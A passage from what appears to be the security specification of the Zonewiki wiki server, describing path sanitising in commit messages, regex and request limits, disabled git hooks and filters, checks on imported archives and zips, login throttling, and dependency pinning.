- **Each word is judged by itself, and as its path reads cleaned**: `main/../dev/x` is dev's, and `dev/plan` in `main/dev/plan` or `~/alice/home/x` inside a path of main is hidden as anywhere.
- **The rest of the line goes with it** ("Taken from ops/Plan (wombat) (MCP)" lands as "Taken from a group's page"), but for a word inside the name of a file the commit itself writes, moves or commits, or of a folder of one.
- **One function judges a word, here and on reading** (`Settings.Names`).
  A word of no place it names lands as written: "client/server", "and/or", `~/ghost` alone, a trailer's `claude/web` (trailers are not set apart: one holding another place's path is replaced).
- **A space of a user the settings don't have is a place by its spelling alone**, as no user's folder stands for it.
  One of a user they have is judged as that space, closed too, or else as the user's folder, shown to that user alone.
- **A made space whose file is a link or can't be looked at is a place too.**
  On reading, a URL naming one whose file is gone while its folder is there is hidden as well (`UnlistedSpaces`; where one store keeps the wiki, while the folder holds something).
- **Where the settings can't tell the places** (their spaces' files not read) and a word needs judging, the commit is refused, never landed raw.
- **The log names the place whose path was replaced**, not the words.
- **Zonewiki's own words never name another place's page**; a wiki a test splits refuses such a message instead.

What isn't covered, and accepted:

- **A path on someone's computer** that reads as a private space (`~/bin/setup`, `~/src/tool`) lands as "a private page" where the wiki has no user `bin` or `src`.
- **An error the server logs before the message is judged** may quote it as it was typed.

### A task snapshot's ids and times

A task snapshot's ids and times are checked (`sanitizeSnapshot` in `go/internal/tasks/tasklogic.go`), on `POST /api/tasks/import`:

| Field | Allowed | Otherwise |
|-------|---------|-----------|
| `id` | A UUID | A new id |
| `spawned_from` | Letters, digits, `-` and `_`, at most 64 | None |
| `created_at`, `closed_at` | As `Timestamp()` writes them, or a day alone | Now |
| A comment's id | As `spawned_from` | A new one |
| `by` on a comment or history entry | What could be a user's name | No one |

The browser builds the task cards from these, so markup in them would be an element on every user's task list, a form among them (the same one click as a form in a page).
The cards escape them as well (`html` in `public/js/html.js`), as a tasks file written by hand may hold anything.

Importing or making a task with an id that is taken tells that it is taken, to somebody who has the id already.

**Nobody is brought in by a snapshot.**
A non-admin's import keeps no name but the sender's own (`importedBy` in `go/internal/tasks/taskby.go`; Who made a change in `docs/spec/users.md`).
Else a user could import a task with a comment "by" a colleague.
And of the rest:

- its assignee is one of its list's members, as for any write;
- a history entry names no one but the sender, not whom it was given to, which would let it be given to them again (`hadAssignee`);
- it has no `spawned_from`, as a `[[task:…]]` of a closed task stands for the task that names it as the occurrence before.

### Regexes from AI clients

A regex from an AI client can't hang the server.
`grep_wiki` runs `git grep` in its own process, killed after 10 s.
Where Go's regexp matches (`replace_in_pages`, and `grep_wiki` without `git grep`), the pattern goes through `clientregex.Compile`: RE2 doesn't backtrack (so no lookarounds or backreferences), but its time grows with the text times the compiled pattern, and to find every match of a line may take a pass for each.
So a pattern over 10,000 bytes, or over 10,000 characters and operators with its repeats written out (`x{1000}` is 1000), or with over 100 ranges that end past ASCII (`[a-ÿ]`: Go looks up each of their characters while it parses `(?i)`), is refused before it is compiled, and the matching stops after the same 10 s (`clientregex.Timeout`) or when the request ends, within a long line too.
A text to find as it stands (`clientregex.Literal`) has no such limit, but stops the same way.
A search stopped is an error, never the matches found so far.

At most half as many such searches run at once as the server has cores, at least two, and one user's take at most half of these (`Wiki.RegexSlot`, of `go/internal/slots`), so no one user keeps the others out.
One more waits, for as long as a search may take and without holding any lock, or until its caller goes away; then it is refused, to be tried again.
What a write by `replace_in_pages` looks at again under the page lock takes none, as the lock lets one at a time do so.
The text it puts in place of the matches comes to at most 16 MB in one call, and no page grows past 16 MB (`pagefiles.TextMax`, the most a request may hold); more is refused, nothing written.

Nor can it read what its asker may not see.
Whether a regex matches, fails or takes long tells what it read, so `grep_wiki`'s engine is handed only the folders its asker sees (`SeenFolders`), never the whole wiki with the hits filtered after.
A failure while matching is said without git's words (`grep_wiki` in `docs/spec/mcp.md`).
`replace_in_pages` reads only the pages its asker may write.

### No hook, fsmonitor or signing of a repository's runs

No hook, fsmonitor command or `gpg.program` runs as Zonewiki's user, whoever put it there (a host's hook, an archive's), named by the repository, the user's git config or the system's.
Every git Zonewiki runs, on any repository (the wiki's, a staged or imported one), has the settings that turn them off in its environment (`basePairs` and `baseEnv` in `go/internal/gitrepo`):

| What could run | What stops it |
|---|---|
| A hook in a hook folder: the repository's `hooks/`, one its config names, hooks `git init` copied from `init.templateDir` | `core.hooksPath=/dev/null` |
| A hook in a config (`hook.<name>.event` and `hook.<name>.command`, git 2.54+), which `core.hooksPath` doesn't reach | `hook.<event>.enabled=false` (git 2.55+) for every event of git's hook list (`hookEvents`), as git has no key for all |
| An fsmonitor command | `core.fsmonitor=false` |
| A `gpg.program` | `commit.gpgSign=false`, `tag.gpgSign=false`, `log.showSignature=false` |
| The program of the remote a partial clone fetches a missing object from (`remote.<name>.uploadpack`, `core.sshCommand`, an `ext::` address) | `GIT_NO_LAZY_FETCH=1`; Zonewiki fetches only by a `git fetch` of its own |
| A filter driver, and any other key that names a command | No key does (A repository's filters and config, below) |

**A caller can't turn one back on.**
The config settings come after a caller's own environment (`Repo.Env`, `Call.Env`), a `GIT_CONFIG_PARAMETERS` in it is left out, and a `-c` or `--config-env` that names one of them, a key of the sections `hook`, `include` or `includeIf`, or an alias that isn't a shell command, is refused before git runs (`settingInArgs`).
`GIT_NO_LAZY_FETCH` alone stands before a caller's environment, which could change it; no caller in Zonewiki's code does.

**The git's version** decides what these settings reach:

- 2.53 and earlier has no hooks in a config and ignores their keys; one without the fixes of 2.43.4 doesn't know `GIT_NO_LAZY_FETCH` either.
- 2.54 has such hooks but not the key that turns them off: Zonewiki refuses to start with it, and with a git whose version it can't read (`gitrepo.CheckHooks`).
- The list of events is git 2.56's (`hookEventsGit`). A newer git isn't refused, and an event it adds would run; `TestHookEventsGuard` fails on such a git until the list is checked against its `hook.c` and hook documentation.

### A repository's filters and config

No setting turns every filter driver off (`filter.<name>.clean` and `smudge`, by any driver name in `.gitattributes` or `info/attributes`), nor every other key that names a command.
So no config reaches git but that of the wiki's own repositories and the host's (`~/.gitconfig`, the system's):

- **An import** never unpacks the archive's (An imported archive, below).
- **An adopt** runs no git in the source or on it and takes neither its config nor its hooks, `info/` or index (Adopting a repository in `docs/spec/deployment.md`).
- **A `.git` Zonewiki didn't make** opens no store: only a folder whose repository is on `.zone/repos`, the list of those it made or took in, is opened as a space's.
  Before it makes a repository Zonewiki asks git whether another one lies around the folder and ignores it (`OuterRepo`: `rev-parse` and `check-ignore`, which run no filter); a folder inside one that doesn't ignore it is refused, and so is one where git gives no answer (out of time, killed) or can't read the repository there (a broken config); another owner's repository, which git won't read, doesn't count.
  A space the settings list elsewhere is closed, every write refused, and the log names `zonewiki space adopt` (A repository per space in `docs/spec/deployment.md`; what the list trusts: Each space is its own repository, above).

A `.gitattributes` in the files can still name a driver the host's config defines.
So each repository Zonewiki makes or takes a history into (at a start, for a made space, by an import, an adopt or the format's switch, an export's copy) is told before its first add or checkout to store files byte for byte (`KeepFilesAsStored`); where that can't be written, nothing is added to it or checked out.
That is the line `* -filter !working-tree-encoding -text !eol -ident` (`gitrepo.AsStoredAttributes`) in its own `.git/info/attributes`, which wins over every `.gitattributes`, their macros, `core.attributesFile` and `core.autocrlf`.
A repository made before Zonewiki wrote that line doesn't get it at a start: there a committed `.gitattributes` still acts.

### An imported archive

`zonewiki import` makes a wiki from a file anyone may have made: the hosted Zonewiki imports what its customers upload (Moving a wiki in `docs/spec/deployment.md`).
A git repository says what git runs (hooks, `core.fsmonitor`, filters, aliases) and where else it reads (alternates), and a tar says where its files go (names, links).
So the import uses neither as it comes:

- **Of the archive, only the history, the settings file and the users' own files are written out**: the repository's objects and refs, `.zone/config`, and `.zone/watch/<user>.json` and `.zone/seen/<user>.json`.
  Its git config, hooks, `info/attributes`, alternates and work tree are never unpacked (`wikiarchive.Read`).
  Its list of repositories (`.zone/archive.json`, format 2) is checked once all is unpacked: a history in a folder it doesn't name, a key not as written or twice, a folder it names with no history, or a list that can't be read refuse the archive; an archive holds one repository per space, each at a store's place (`main`, a made space's name, `~/<user>/<space>`), and a user's folder only for a user the archive's settings list, otherwise it is refused, writing nothing.
  An archive of an older wiki (one repository at the top), and one whose list of repositories can't be read or says another format, is refused before anything is fetched (An import in `docs/spec/deployment.md`).
  The import writes `.zone/repos` for the histories it fetched.
- **Only files and folders**: a link or a device where one of those should be, a name that leads out of the archive (`..`, a leading `/`), a backslash or a control character in a name, a file named twice, a name that is both a file and a folder, refuse the whole archive.
  These checks are made in one unpacking (`wikiarchive.Unpack`) whatever the archive's format, a tar's or a zip's, which only gives the entries (a zip's links are in its mode bits, its names must be UTF-8, and the bytes counted are those written, never the size its header states).
- **The history is fetched** into a repository the import makes, with git checking every object (`transfer.fsckObjects`); the files are checked out of that, links in the history as plain files (`core.symlinks=false`).
  A `.gitattributes` in the history is a file like any other: it changes no file's bytes and runs no filter (`KeepFilesAsStored`, set in each repository before its checkout), the host's git config's neither; each file is written as it is stored, in its encoding and with its line ends.
  So no hook of the archive's runs, at the import or at any commit Zonewiki makes afterwards, and nothing in the wiki's folder points out of it.
- **A size is kept**: with `--max-size`, unpacking stops past it, and the files a history would check out are counted before they are, at the size they are stored, which is the size they are written with; so neither a tar nor a compressed history fills the disk.
- **The settings file** goes through the parser and the checks a start uses; one that fails them is refused.
  The settings that are a host's are left out, and with `--users-only` all but the users, the groups and how the wiki reads:
  an archive can't say which hosts the wiki answers to, what its pages may load, who may sign up, or that it has no login.
  What it does say is who its users and admins are, with their password hashes: an imported wiki is its archive's maker's, as it would be had they made it there.
- **A user's file is never copied**: what a user watches, has read and wants mailed is read out of the archive's file (at most 1 MB) into what Zonewiki keeps there, and written anew, for a user the imported settings name.
  A watch is only ever a name asked of the permission model when its news is looked for, so one of a page its user can't see, or of no page, tells nothing; a kind of mail goes out only to a confirmed address and only if it is one of that user's to have (`mails`).
- **Nothing else of the archive's `.zone/`** is taken: no session key (which would let its maker sign sessions), no OAuth grants, no links.

An export is as confidential as the wiki it came from: it holds every user's private pages and the password hashes, whoever runs the command (the wiki's folder is theirs to read anyway).
There is no export or import of a whole wiki in the browser or over MCP.
Tests: `tests/test_transfer.py`, `go/transferrepos_test.go`, `go/transferattributes_test.go`, `go/internal/wikiarchive/wikiarchive_test.go`, `go/internal/wikiarchive/repos_test.go`, `go/internal/wikiarchive/unpack_test.go`.

### An uploaded zip of notes

Import pages (Importing pages in `docs/spec/editor.md`) takes a zip anyone who may write uploads in the browser, and its notes become pages.
The zip and what it holds are untrusted, so:

- **It is unpacked by the same checks** (`wikiarchive.Unpack`, above): every name, kept or not, stays inside the folder unpacked into; links and devices are never written; a file twice, a name both a file and a folder, a name that isn't UTF-8 refuse the whole zip.
  A vault's `.obsidian/`, `.trash/` and `.git/` are never written out, so no git config or hook of the zip's is ever on disk.
- **Its sizes are capped**: the zip itself by upload-max (its body by upload-max and 64 KB for the form, on `Content-Length` before it is read, and counted as it is written), what it unpacks to by four times upload-max and by the room storage-max leaves (what waits in `.zone/` isn't counted by storage-max, so it is held to it on arrival), the files and folders it unpacks by 20,000, the folders it makes for them by as many again, whether the zip lists them or only a file's name has them, none more than 100 deep (`importMaxDepth`), and its list of all it holds by 32 MB, as that is read into memory (`importMaxList`).
- **One is worked on at a time** in the whole wiki (`importTurn`), as an import holds its pages' texts in memory; a user's newer upload ends the work on their older one.
- **It waits where no route reaches**: in `.zone/imports/<random id>/`, out of git and out of an export, the zip deleted as soon as it is unpacked; only its uploader's requests find it (`UploadedBy` in `go/internal/access/access.go`; another's id is 404, as one that isn't there), and it is gone after an hour, at Cancel, at the uploader's next upload, and at a start (The waiting import in `docs/spec/editor.md`).
- **What it writes goes through the wiki's rules**: the folder is checked as a page's is (`checkImportFolder`: a place the uploader may write, not there yet), every page's path by `SafePath`, every file's name as an upload's, the whole write is one operation under the page lock (`ImportOp`, `writesPages`), and a note can't become a folder's guide (Guides are their owners' to write, above).
  The pages are markdown like any other: rendered under the page policy, their raw HTML defused.
- **The routes are closed to viewers and visitors** (not in `viewerWrites`, `visitorRoutes`), and the Origin check holds for the upload, Import and Cancel as for every POST.

Tests: `tests/test_import.py`, the probes in `tests/test_places.py` and `tests/test_roles.py`, `go/internal/wiki/imports_test.go`.

## Throttling

Wrong passwords and wrong MCP tokens are throttled per client, and counted for each account a try was for (`Throttle`, in memory).
The account is the user the login form names, by user name or confirmed mail address (one count for both; an address that is no user's counts with what isn't a user name, as one account `?`), or whose password Change password, Connect an assistant and OAuth's Allow ask for; `""` for what names no one (the wiki's one password, a token, a code, a link).

| Rule | Numbers |
|------|---------|
| Free tries for an account | 5 failures in a row |
| Then each try waits | 1 minute, doubling up to an hour (429; the login page says how long, `/mcp` sends `Retry-After`) |
| One account, guessed from one client | 33 guesses in the first day (`TestGuessesInADay`) |
| A client's total over all accounts | Past 20, every try waits as above; drops by one an hour |
| Many names, guessed from one client | 49 guesses in the first day, one an hour after |
| Forgotten | An account's count a day after its last wrong try, a client's total once it is down to none (`Throttle.Failed` sweeps them); all at a restart |

A success clears that account's count and no other, so signing in as oneself between guesses at someone else's password forgets none of them.
The client's total is never cleared by a success.
There is no count of an account over all clients: anyone anywhere could then lock its user out, an admin too.
Secrets are compared as bytes (`SameSecret`), so non-ASCII passwords work.

### The counts

Each with the same numbers (`NewThrottle`):

| Count | What it counts |
|-------|----------------|
| The password's (`loginThrottle`) | The login page, Change password, a token made on Connect an assistant, Allow on OAuth's consent page |
| The token's (`mcpThrottle`) | `/mcp`, `/git/`, the file routes with a token or an upload ticket, OAuth's `/oauth/token` |
| The welcome links' (`welcomeThrottle`) | A link that doesn't work (`/welcome/<token>`); a user name the sign-up link's form refuses, counted under that link |
| The space names' (`spaceNameThrottle`) | A new space refused because its name is or was one, by client and user (**New space** on `/spaces`; not a private space's); a space made clears it, another refusal doesn't count (A space's name in `docs/spec/users.md`) |
| The problem reports' (`reportThrottle`) | Each report given to the mail, sent or not, by user and not by client; one refused before doesn't count (Reporting a problem in `docs/spec/navigation.md`) |

So an assistant's mistakes don't lock its user's browser out.
Sign-up has caps of its own: 5 mails a client and 50 in all an hour (Sign-up in `docs/spec/users.md`).

### A few password checks at a time

A check, and a new password's hash, is 600,000 rounds of PBKDF2 on a core.
They run on at most half the cores at once, wiki-wide (`keySlots`, at least one).
So clients guessing from many addresses, each with its free tries, can't keep every core busy.
A try past the bound waits its turn, briefly, rather than fail.

A client's tries are also checked one at a time (`Throttle.Try`: the wait, the check and the count as one step).
Otherwise tries sent at once would all be let in before the first counts as a failure, and a hundred connections would be a hundred guesses per wait.

### Who the client is

The client (`clientKey`) is the remote address, an IPv6 address by its /64 (`network`).
A client has that whole network to take addresses from, and each would otherwise have tries of its own.

**Behind a trusted proxy** (`trusted-proxies` in the settings file; unset: loopback), the client is the last `X-Forwarded-For` entry that isn't itself a trusted proxy: the one the proxy appended.
Entries before it are the client's to make up.
Every `X-Forwarded-For` line counts, in the order they came, as one list: a proxy that adds a line of its own (HAProxy's `forwardfor`) leaves the client's line first, which alone would let a client name a new address with every guess.
It is taken by its address alone (`forwardedAddr`):

- a port with it (`203.0.113.9:4711`, `[2001:db8::1]:4711`) is dropped, as it would make each connection a client of its own;
- an entry that is no address (`unknown`) counts as the hop that appended it, not as the entry before it, which the client wrote.

Anyone else's `X-Forwarded-For` is ignored.
A client on the LAN reaches Zonewiki without a proxy, and could otherwise send a new one with every guess and never be throttled.

**On a Unix socket** (`--addr unix:PATH`, A Unix socket in `docs/spec/deployment.md`) the peer is the proxy, whatever `trusted-proxies` says (`OnSocket`).
It has no address for the setting to name, and only what is on the machine and may reach the socket's path connects there.
Without the header it counts as `127.0.0.1`.

**An untrusted proxy**: a peer on a private network that sends the header without being trusted (likely a proxy in a container network, `172.17.0.1`) is named once in the log, with the `config set trusted-proxies` that trusts it.
Until then its clients count as one.

**Idle exit**: a Zonewiki that exits when idle (`ZONE_IDLE_EXIT`, Started by systemd in `docs/spec/deployment.md`) stays up while the password's or the token's count remembers a wrong try (`Throttle.Remembers`), so neither is lost to an exit.
The other counts are forgotten by an exit. For the problem reports' that is by decision: staying up a day for each report would cost a hosted wiki more than a few reports sooner.

## Limits

| What | Limit | Section |
|------|-------|---------|
| A request's body | 16 MB; an upload, a zip to import, 100 MB or `upload-max` | Request bodies |
| What the wiki holds | `storage-max` | Storage limit in `docs/spec/users.md` |
| A search query | 500 characters, 32 words, 8 looked for as typos | Search queries |
| Connections | 100 at a time; a stalled one closed after 10 s (headers) or 60 s | Slow clients |

### Request bodies

Request bodies are capped (`checks`), so one request can't fill the server's memory or disk:

- at most 16 MB (`bodyMax`: a page, a task, an MCP call);
- an upload (`/api/upload`) 100 MB, or the settings' `upload-max` (`Settings.UploadLimit`; reloaded with them, so a change needs no restart).
- a zip of notes to import (`POST /import`) `upload-max` and 64 KB for the form's other fields (`ImportFormMax`), its zip itself `upload-max` (An uploaded zip of notes, above).

A body over it is refused with 413 (`Too large: at most 16 MB`, the size as `FormatSize` writes it) on its `Content-Length`, before it is read.
A zip to import over it is let through unread instead (its body empty, the request marked `importTooBigKey`), past the setup gate and sign-in as any request, for `importUpload` to answer with the form and why (413): what was chosen in the form is lost with the body.
Go answers it without reading the rest, and closes the connection, so a browser still sending may show a reset instead; the form checks the zip's size as it is chosen (`js/importform.js`), so a browser sends one that big only without JavaScript.
One sent without a length (chunked) is cut at the limit (`http.MaxBytesReader`, `tooLarge`), and the routes that read whole bodies (the page writes, `/mcp`, the preview, the tasks API) answer that with 413 too.
Go itself reads a form sent urlencoded only up to 10 MB, unless its body is an `http.MaxBytesReader`: a route's body put back after it was read stays one (`bodyAgain`), so a form too is read up to the 16 MB.
A form that can't be read whole (over the limit: 413; broken off or garbled: 400) is never taken for one whose fields are empty where that means something, as no groups, not listed or the default (`formRead`: every page write's form (`writesPages`), every admin's, a new group or space and its settings, a password's or address's change, a token's making and end, what an assistant is allowed, a watch, the pins).
Nor is a form read whole that lacks a field the browser sends even when it is empty, where empty takes away what was set: a user's groups or address, a group's people, owners or included groups, a space's members or title, the wiki's timezone; or where its lack would give more: what an assistant sees (`choose`), the rows Mark read on Updates names, or which group a form was opened for (`id`, `was`: A form open while its group changes in `docs/spec/users.md`) (400, `formRead` with the field's name).
A checkbox not ticked is sent by no browser, so **Listed** left out still means not listed.
A field sent as a file is refused too (400), in every form `formRead` reads.
OAuth's `/oauth/token` and `/oauth/revoke` answer such a form as JSON (`invalid_request`, `oauthFormUnread`), before a code is taken or a try counted.
One order holds for a form that is a try, at a password or a token, or an ask for a reset link: the body's limit, the form read, the throttle or cap, and only then what it says is checked.
So a form that can't be read whole is no try and is told nothing (`/login`, `/password/forgot`, `/password`, `/oauth/token` …), while every wrong password or token that is checked counts, and every ask; the form comes before the throttle because it names the account a try is for.
A garbled query of a GET is refused (400) where the filter lost from it would have narrowed the answer: the tasks a scope names and their export (`/api/tasks`, `/closed`, `/closed-years`, `/closed-count`, `/export`), `/tasks`, `/changes`, `/search`, `/api/search`, `/api/mentionable`.
The answer says so in words, since a link or a typed address leads there.
What the whole wiki may hold is `storage-max` (Storage limit in `docs/spec/users.md`).

### Search queries

A search costs what a few words do (A query is a few words in `docs/spec/search.md`):

- a query is cut at 500 characters; an assistant's longer one (`search_wiki`, `search_tasks`) is refused;
- it ranks by at most 32 distinct words;
- only 8 of those that match nothing are looked for as typos, each among every word of the index;
- with semantic search the tokenizer stops at the model's 512 tokens and costs n log n in a word's length.

Without these limits one GET of `/api/search` as long as an address may be (a megabyte, which a public wiki's visitor reaches) would keep a processor busy for hours, as there is no limit on the time a route takes (Slow clients, below).

### Slow clients

A client that stands still doesn't hold a connection (`noStalls` in `go/internal/web/stalls.go`, around every route).
Zonewiki serves at most 100 connections at a time (`limitListener`), so a hundred clients that sent half a request and then nothing, or asked for a large file and never read it, would otherwise take all of them.

| What | Time |
|------|------|
| A request's headers | 10 s (`ReadHeaderTimeout`) |
| A connection between requests | 60 s (`IdleTimeout`) |
| Each read of a request's body, each write of a response | 60 s (`stallTime`; `steadyBody`, `steadyWriter`, a deadline set anew each time) |
| A body a route never reads | 60 s from the request's start |
| A form's first field, which names its page's user | 60 s in all (`pageNamed`, by `readWithin`), then lifted (`readAsItComes`): the rest takes as long as it takes; 408 past it |
| A problem report's form, in all | 5 minutes from its turn (`reportBodyWait`, by `readWithin`); a user's reports go one at a time, and one that waited 5 minutes for its turn is refused (408, as a slow one) |

One that gets nowhere fails, and the connection is closed.
There is no other limit on a whole request (but for a clone's, `gitBodyWait`): a large upload or download over a slow line takes as long as it takes, while it moves.
Nor is there one on what a route does between reading and answering (a search, a git command).

This ends stalled connections, the forgotten and the careless.
A client that sends a byte a minute on a hundred connections still holds them: on a wiki open to the internet, that is the reverse proxy's to limit.
Tests: `go/internal/web/stalls_test.go`.

## Supply chain

### No secrets in the repo

`.env` (tokens, password) is gitignored.
A pre-commit hook (`.githooks/pre-commit`, gitleaks) refuses a commit with a secret in it, and CI's **leaks** job scans every commit (`./run.sh leaks`; Secret scanning in `docs/spec/testing.md`).

### Code scanning

On GitHub, CodeQL reads Zonewiki's Go, its browser code, its scripts and the workflows for flaws (`.github/workflows/codeql.yml`): on every push to main and pull request, and once a week.
Its findings are under the repository's **Security** tab, **Code scanning**.

CodeQL follows a request's value to where it is used (a file opened, a redirect sent, HTML written) and reports the way unless something it knows as a check lies on it.
Zonewiki's checks are its own functions, which CodeQL can't judge, so two files tell it:

| File | Says |
|------|------|
| `.github/codeql/extensions/zone-go/models.yml` | Which functions make a value safe, and for what: `SafePath`, `UploadPath`, `UploadName`, `PlaceOf`, `mdtext.ToSlug`, a list's folder and an archive's month for a path, `renderMd` for HTML, `isLocalPath` for a redirect |
| `.github/codeql/codeql-config.yml` | What is not scanned: `tests/`, whose test doubles read as flaws and ship nowhere |

A row in the models stops CodeQL from looking behind that function, so only one that really checks or cleans goes there, never one that trusts its caller.
A new check gets a row when its alerts show it is needed; a renamed one takes its row along (the test fails for a row without its function).

Some checks can't be said this way, and their alerts are dismissed by hand on GitHub, each with its reason:
a name looked up in the settings or compared with a list of known ones,
a check inside the function that is the check (`SafePath` asks the file system about the path it judges),
and browser code, whose functions the models don't reach.

It is a workflow of its own because GitHub's default setup reads neither file from the repository; default setup stays off in the repository's settings, or GitHub refuses the workflow's results.
Test: `test_codeql_is_told_of_checks_that_exist` in `tests/test_image.py`.

### CI runs no stranger's code with the host's engine

Forgejo's runner gives its jobs the host engine's socket, which is root on the host, and the image job pushes with the registry's token from there (Forgejo's runner in `docs/spec/deployment.md`).
So a pull request from another repository (a fork) runs no job there.
The checks run only for a push, a run started by hand, or a pull request from a branch of the repository itself (`if:` in `.forgejo/workflows/ci.yml`), and the jobs after them need them.

That holds for the workflow as this repository has it.
A fork's pull request brings its own: Forgejo runs a `pull_request` from the workflow files in the pull request, so a stranger can take the `if:` out, or add a job.
What stops them is Forgejo's, not the file's:
it runs no workflow of a fork's pull request until someone with write access approves it on the pull request (each time, unless **Approve always** trusts its author), and it gives such a run no secret (`REGISTRY_TOKEN`, `PUBLISH_KEY`, `PUBLISH_CHECK` are empty) and a token that only reads.
So approving a fork's run gives its code the runner's host: approve none from someone you wouldn't give it to, never **Approve always** a stranger, and read what it runs (its workflows, `run.sh`, the tests) first.

GitHub's runners are machines of their own per job, and a pull request's job gets no secret and a token that only reads, so the same checks run there for every pull request.
Test: `test_forgejo_runs_no_forks_code` in `tests/test_image.py`.

### What builds Zonewiki is named by hash

A tag is a name its publisher, or whoever took over their account, can move to other content.
The CI that follows it builds and pushes the image every NAS pulls, with the registry's token.
So what builds Zonewiki is named by hash:

- **the base images by digest**, each the tag's multi-arch index: `ARG UBUNTU=ubuntu:26.04@sha256:…` in the `Containerfile`, used by its three stages; the Playwright image in `Containerfile.tools`; the job container `docker:…-cli@sha256:…` in `.forgejo/workflows/ci.yml`;
- **every CI action by its commit**, in every workflow: `uses: actions/checkout@<40 hex> # v4.4.0`;
- **Go, gitleaks, ast-grep and the model**, by version and SHA-256 (Pins and vendored libraries, below);
  **gopls**, which only reads the code in the tools image, by version, built there with its Go and its modules checked by Go's checksum database;
  **ESLint and TypeScript** (its type check alone), which only read the browser's code in the tools image, by `tests/eslint/package-lock.json` (each package's version and hash, installed with `npm ci --ignore-scripts`).
  Nothing else runs the model: the binary does, in Go (Running the model in `docs/spec/search.md`), so no runtime or native library is downloaded, linked or loaded.

Two things are not.
On GitHub `docker/setup-buildx-action` (pinned by its commit) starts BuildKit from the `moby/buildkit` image by its tag (`buildx-stable-1`, its default).
So the builder of the published image is named by tag, not by hash.
And the tools image (which builds the release binaries) takes git from the git-core PPA (Launchpad's `~git-core/ppa`, a third party's), its newest at each uncached build, unpinned: Ubuntu's git is 2.43, without the config-based hooks whose turning off the tests check (they need 2.55 or later, and the build fails on an older one).
The PPA is trusted through its signing key, kept in the repo (`git-core-ppa.asc`) and checked against its fingerprint in `Containerfile.tools` before apt trusts it; its packages are not named by version or hash.

The release binaries are built in the tools image with its pinned Go (Release binaries in `docs/spec/deployment.md`), and their sums are published beside them (`SHA256SUMS`).
The job attaches them with the runner's own `gh`, GitHub's tool on GitHub's runner image, which no workflow pins, rather than with another party's action.

A pin doesn't follow updates.
Bump the base images' digests now and then (the `Docker-Content-Digest` of the registry's manifest for the tag, or `skopeo inspect`), and an action's commit with its version comment.
Test: `test_base_images_and_ci_actions_are_pinned_by_hash` in `tests/test_image.py`.

### Pins and vendored libraries

Read this before adding or updating a dependency, a vendored library, the model or a pin (Dependencies in `AGENTS.md` is the short form).

`go/go.mod`: `github.com/yuin/goldmark` (markdown), `golang.org/x/text` (search's case folding and NFKD), `golang.org/x/sys` (system calls Go's own `syscall` lacks: Linux's statx, which tells a mount apart for an adopt and for a space deleted for good, a rename that replaces nothing, and an adopt's look at a folder it holds open).
Beside them the SQLite store's driver, `modernc.org/sqlite` (SQLite in Go, no cgo), with the modules it needs and `modernc.org/libc` at the version the driver's own `go.mod` names: only a build with the tag `sqlitestore` links them, so the released binaries are the same bytes as without them in `go.mod`.
`scripts/released-modules.sh` fails a release binary (and `./run.sh test`'s plain build) whose `go version -m` names a module but goldmark, x/text and x/sys; the notices in `THIRD_PARTY_LICENSES` are for those three.
Nothing else; add a dependency only when it clearly pays for itself.
**Everything is pinned to an exact version** but the tools image's git (What builds Zonewiki is named by hash, above) (`go.sum` checks the modules; the Containerfiles pin Go, gitleaks, ast-grep and the model by version and SHA-256, and gopls by version, its modules checked by Go's checksum database; `tests/test_image.py` checks that they agree): to update,
raise a version,
run `./run.sh test` and `./run.sh e2e`,
and commit the new pins.
**What Zonewiki ships keeps its license notices**: a new or updated Go module a release links (not the SQLite driver's, above), Go release or model changes `THIRD_PARTY_LICENSES`, a new vendored library brings its `LICENSE`; `tests/test_image.py` checks.
The binary carries them all (`zonewiki licenses` prints them).

- `highlight.js` 11.9.0 is vendored in `public/vendor/highlight/`, committed as downloaded: no CDN, no npm.
  Pages load nothing from other hosts.
  To update it, replace the three files with a newer release's.
  Likewise gemoji 4.1.0's `db/emoji.json` (and its LICENSE) in `public/vendor/gemoji/`, fetched by the browser only when emoji completion first opens.
  KaTeX 0.19.0 and Mermaid 12.3.0 likewise,
  from their npm packages (`dist/`): KaTeX's `katex.min.js`,
  `katex.min.css` and `fonts/*.woff2` (browsers take the woff2 the CSS names first) in `public/vendor/katex/`,
  Mermaid's `mermaid.min.js` (the one-file build that sets `window.mermaid`) in `public/vendor/mermaid/`,
  each with its LICENSE;
  a page loads them only when it has math or a diagram (`js/figures.js`).
  They are committed raw, so they stay readable and greppable; the release builds (the `Containerfile`'s build stage, `./run.sh binaries`) pack a copy of `public/` with `scripts/pack-vendor.sh`, which replaces each `.js`/`.css` under `vendor/` over 100 KB with `name.gz` (`gzip -9n`): a binary 4 MB smaller, served as kept to a browser that takes gzip and unpacked to one that doesn't, at the same URL (`go/internal/web/static.go`); `run.sh` swaps the packed files in with `go build -overlay`, so the checkout is never changed, and a plain `go build` embeds the raw files (`tests/test_image.py` checks the packing);
  To update, replace those files with a newer release's and run `./run.sh e2e` (`tests/e2e/test_figures.py`); for Mermaid also `python3 docs/licenses/mermaid_notices.py VERSION`, and check the licenses of what it now bundles.
- Tiptap 3.35.2, the visual editor's library, is the one vendored library bundled rather than downloaded: `public/vendor/tiptap/tiptap.js`, with Tiptap's `LICENSE` and the notices of every package in it (`THIRD_PARTY_LICENSES`).
  `scripts/tiptap-bundle/build.sh` makes it from `package.json` (exact versions) and `package-lock.json` (every package by its SHA-512): `npm ci --ignore-scripts` in a temp folder outside the repo, so no package's install script runs, then esbuild, whose banner names the versions.
  It patches one line of `@tiptap/extension-list` (an ordered item's `contentIndent` forgot the `.`, so a code block in an item gained a space at every save), and the build fails if that line is no longer there.
  It runs only to update the library, never in a build: raise the versions in `package.json`, regenerate the lock (`npm install --package-lock-only --ignore-scripts` there), run `build.sh`, read the license diff, run `./run.sh e2e` (the visual editor's tests and its round trips), and commit the lock and the output; `tests/test_image.py` checks the banner against `package.json` and that every lock entry has an exact version and a hash.
- Semantic search's model is run by the binary itself (`go/internal/encoder`: its network in Go, no runtime, no cgo; Running the model in `docs/spec/search.md`),
  on Go's `simd` package, an experiment of Go 1.27: both Containerfiles build with `GOEXPERIMENT=simd` (`tests/test_image.py` checks),
  and a build without it has the same arithmetic in plain loops, many times slower (`kernels_plain.go`; `./run.sh test` tests both).
  A Go update may change `simd`: the package's tests and `./run.sh retrieval` say whether the vectors stayed.
  With `ZONE_SEMANTIC_SEARCH` on at build time the image has the model in `/opt/zonewiki-model` (the `Containerfile`'s `semantic` stage, its own layer); elsewhere it is downloaded on first use.
- The tests' Python packages (`tests/requirements.txt`: pytest, pytest-xdist, Playwright, werkzeug), pinned too, live only in the tools image;
